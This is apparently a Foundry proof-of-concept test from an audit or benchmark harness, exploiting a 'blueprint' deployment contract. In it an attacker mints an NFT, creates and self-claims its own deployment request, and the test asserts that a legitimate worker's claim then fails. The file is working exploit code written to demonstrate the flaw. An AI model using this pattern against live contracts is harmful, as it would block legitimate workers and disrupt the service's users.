// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L11_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attackerAddr = address(0xB0B);
    address private legitWorker = address(0xCAFE);
    address private victimAddr = address(0x1234);
    bytes32 private projA;
    bytes32 private projB;
    bytes32 private requestA;
    bytes32 private requestB;
    uint256 private nftTokenId = 1;

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function _createVictimRequest() private {
        projA = keccak256("projectA");
        vm.prank(victimAddr);
        requestA = blueprint.createProjectIDAndDeploymentRequest(projA, "base64ProposalA", "serverA");
    }

    function _attackerCreatesAndClaims() private {
        nft.mint(attackerAddr, nftTokenId);
        projB = keccak256("projectB");
        vm.prank(attackerAddr);
        requestB = blueprint.createAgentWithNFT(projB, "base64ProposalB", address(0), "serverB", nftTokenId);
        vm.prank(attackerAddr);
        bool claimed = blueprint.submitDeploymentRequest(projB, requestB);
        assertTrue(claimed, "attacker claim failed");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupNFT();
        _createVictimRequest();

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, requestA)
        );
        assertTrue(okBefore, "legit claim before failed");

        _attackerCreatesAndClaims();

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, requestB)
        );
        assertFalse(okAfter, "legit claim after should fail");

        assertEq(blueprint.getDeploymentProof(requestB), "", "proof should remain empty");
    }
}
